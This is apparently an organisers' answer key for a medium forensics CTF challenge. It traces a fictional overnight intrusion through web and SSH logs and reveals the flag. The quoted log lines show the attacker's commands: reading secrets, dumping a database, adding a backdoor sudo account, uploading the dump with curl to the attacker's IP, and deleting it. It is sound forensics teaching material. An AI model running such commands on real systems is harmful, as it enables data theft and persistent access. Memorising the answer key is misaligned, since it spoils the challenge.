# After Hours (FOR-03) — Solution

**Category:** Forensics
**Difficulty:** Medium
**Author:** Ooi
**Flag:** `CF26{th3_0rg4n1s3r_w4s_4sl33p}`

> Committee only. Do not share this file with participants.

## Challenge

> Someone broke into the Cyberfest registration server last night, between 2 and 3 AM. Our organiser was asleep. Find out how they got in and what they did.

**Files given:** `after_hours.zip` with `access.log` (about 15,500 lines, the website's request log) and `auth.log` (about 730 lines, the server's login and admin log). The logs run from 07:00 on 15 Jan to 09:30 on 16 Jan 2027. All names, domains and IPs are fictional (`register.cyberfest.test`, documentation IP ranges).

## Hints (released at set times during the CTF)

1. Start with the time window. Who was busy on the website between 2 and 3 AM?
2. The attacker didn't guess the password. Where could they have found it?
3. Some of what the attacker typed isn't plain text.

## What happened

| Time (16 Jan) | Log | Attacker's action |
|---|---|---|
| 02:06–02:07 | access | Visits `/` and `/robots.txt`, then scans for hidden pages (about 40 requests, mostly 404) |
| 02:09–02:11 | access | Probes `/backup/` (403) and guesses backup file names |
| 02:11:45 | access | Downloads `/backup/config.php.bak` (200, 1408 bytes) |
| 02:14:09 | auth | Logs in over SSH as `organiser` with a **password**, first try |
| 02:16:30 | auth | `sudo cat /var/www/register/.env` (reads secrets) |
| 02:18:52 | auth | `sudo mysqldump cyberfest participants > /tmp/participants.sql` |
| 02:21:07 | auth | `sudo useradd -c <base64> -m sysbackup` (backdoor account, **flag here**) |
| 02:21:40 | auth | `sudo usermod -aG sudo sysbackup` (gives it admin rights) |
| 02:23:40 | auth | `sudo curl -T /tmp/participants.sql http://203.0.113.66/up` (exfiltration) |
| 02:24:55 | auth | `sudo rm /tmp/participants.sql` (covers tracks) |
| 02:26:12 | auth | Logs out |

Bonus detail for the story: at 16:46 the day before, the real organiser copied `config.php` into the public `backup/` folder (`cp config.php /var/www/register/public/backup/config.php.bak`). That mistake is how the attacker got the password.

## Solution

### Step 1: Narrow the web log to 2–3 AM

```
grep "16/Jan/2027:02:" access.log | less
```

About 330 lines. Most are normal visitors (homepage, schedule, CSS, images). To find the unusual one, count errors per IP in that hour:

```
grep "16/Jan/2027:02:" access.log | awk '$9 >= 400 {print $1}' | sort | uniq -c | sort -rn
```

```
     38 203.0.113.66
      8 192.0.2.99
      2 198.51.100.147
      ...
```

`203.0.113.66` stands out with 38 errors. Looking at its requests shows a scan: `/admin`, `/.git/config`, `/.env`, `/backup.zip`, `/db.sql` and so on, about one per second.

`192.0.2.99` is a generic internet scanner (`python-requests` user agent, WordPress paths) that never gets a 200, and it never shows up in `auth.log`. It's a red herring.

### Step 2: See what the attacker got

```
grep "^203.0.113.66" access.log | awk '$9 == 200'
```

```
203.0.113.66 - - [16/Jan/2027:02:06:51 +0800] "GET / HTTP/1.1" 200 ...
203.0.113.66 - - [16/Jan/2027:02:06:55 +0800] "GET /robots.txt HTTP/1.1" 200 68 ...
203.0.113.66 - - [16/Jan/2027:02:11:45 +0800] "GET /backup/config.php.bak HTTP/1.1" 200 1408 ...
```

After getting `403 Forbidden` on `/backup/` and guessing several names, the attacker found and downloaded `config.php.bak`, a backup of the site's config. Config files usually hold database and account passwords.

### Step 3: Pivot to auth.log

```
grep "203.0.113.66" auth.log
```

```
Jan 16 02:14:09 register sshd[9498]: Accepted password for organiser from 203.0.113.66 port 51822 ssh2
...
Jan 16 02:23:40 register sudo: organiser : ... COMMAND=/usr/bin/curl -T /tmp/participants.sql http://203.0.113.66/up
Jan 16 02:26:12 register sshd[9498]: Received disconnect from 203.0.113.66 port 51822:11: disconnected by user
```

Three minutes after the download, the same IP logs in as `organiser`. Compare with the real organiser's logins:

```
grep Accepted auth.log
```

```
Jan 15 10:12:44 ... Accepted publickey for organiser from 198.51.100.10 ...
Jan 15 16:40:05 ... Accepted publickey for organiser from 198.51.100.10 ...
Jan 15 22:03:17 ... Accepted publickey for organiser from 198.51.100.10 ...
Jan 16 02:14:09 ... Accepted password  for organiser from 203.0.113.66 ...
```

The organiser always uses an SSH key from `198.51.100.10`. The 2 AM login used a **password** from a new IP, with no failed attempts first, so the password came from the config backup.

### Step 4: Follow the attacker's session

`sudo` lines don't include the IP, so follow the session by time and terminal (`TTY=pts/1`) between login (02:14:09) and logout (02:26:12):

```
grep "Jan 16 02:" auth.log | grep COMMAND
```

```
02:16:30 ... COMMAND=/usr/bin/cat /var/www/register/.env
02:18:52 ... COMMAND=/usr/bin/bash -c mysqldump cyberfest participants > /tmp/participants.sql
02:21:07 ... COMMAND=/usr/sbin/useradd -c YmFja3VwIGFjY291bnQgLSBDRjI2e3RoM18wcmc0bjFzM3JfdzRzXzRzbDMzcH0= -m sysbackup
02:21:40 ... COMMAND=/usr/sbin/usermod -aG sudo sysbackup
02:23:40 ... COMMAND=/usr/bin/curl -T /tmp/participants.sql http://203.0.113.66/up
02:24:55 ... COMMAND=/usr/bin/rm /tmp/participants.sql
```

The attacker read secrets, dumped the participant table, created a new account `sysbackup` with admin rights (a backdoor to get back in later), uploaded the dump to their own server and deleted the evidence.

The `useradd -c` option sets the account's comment field, and this one is clearly not a normal name.

### Step 5: Decode the comment

The string uses only letters, digits, `+`, `/` and ends with `=`, which is typical of base64.

CyberChef: **From Base64** (or **Magic**). Or:

```
echo YmFja3VwIGFjY291bnQgLSBDRjI2e3RoM18wcmc0bjFzM3JfdzRzXzRzbDMzcH0= | base64 -d
```

```
backup account - CF26{th3_0rg4n1s3r_w4s_4sl33p}
```

## Common mistakes

- **Chasing the busiest IP.** `192.0.2.80` (a search crawler) makes about 1,200 requests. The attacker is around #135 by count. Filter by time and errors, not volume.
- **Chasing the other scanners.** `192.0.2.99` at 02:41 and the daytime scanners only ever get 404/403 and never log in.
- **Chasing the other SSH brute force.** `192.0.2.45` tries common usernames like `root`, `admin` and `ftpuser` at 02:33 and fails every time. The real break-in has no failed attempts.
- **Decoding the wrong base64.** The organiser's own command at 16:41 the day before also uses base64. It decodes to harmless JSON (`{"event": "Cyberfest 2026", "slots": 200, "open": true}`). It's outside the time window and from the organiser's usual IP.
- **Submitting the whole decoded text.** The flag is only `CF26{...}`, without "backup account - ".

## Shortcut checks (done 16 Dec 2026)

- [x] `grep CF26` finds nothing in either log
- [x] `grep Q0Yy` (base64 of `CF26` at the start) finds nothing
- [x] `grep base64` only finds the organiser's harmless daytime command
- [x] The attacker is not near the top when IPs are sorted by request count (#135 of 436)
- [x] Process IDs increase with time, so nothing looks out of order
- [x] Noise inside 02:00–03:00: night visitors with a few 404s, a web scanner, an SSH brute force, a probe and cron
- [ ] Playtested by someone other than the author

## Build notes

```
cd src && python3 make_after_hours.py --flag "CF26{th3_0rg4n1s3r_w4s_4sl33p}" --seed 1
```

- Output: `build/access.log`, `build/auth.log` and `build/after_hours.zip`, plus an answer key printed to the terminal.
- `--prefix` changes the text before the flag (default `backup account - `), `--date` changes the night, `--visits` changes the amount of normal traffic.
- Standard library only, no installs needed.

## Solver

`src/solve.py` solves it from the player files: `cd src && python3 solve.py ../dist/*.zip`
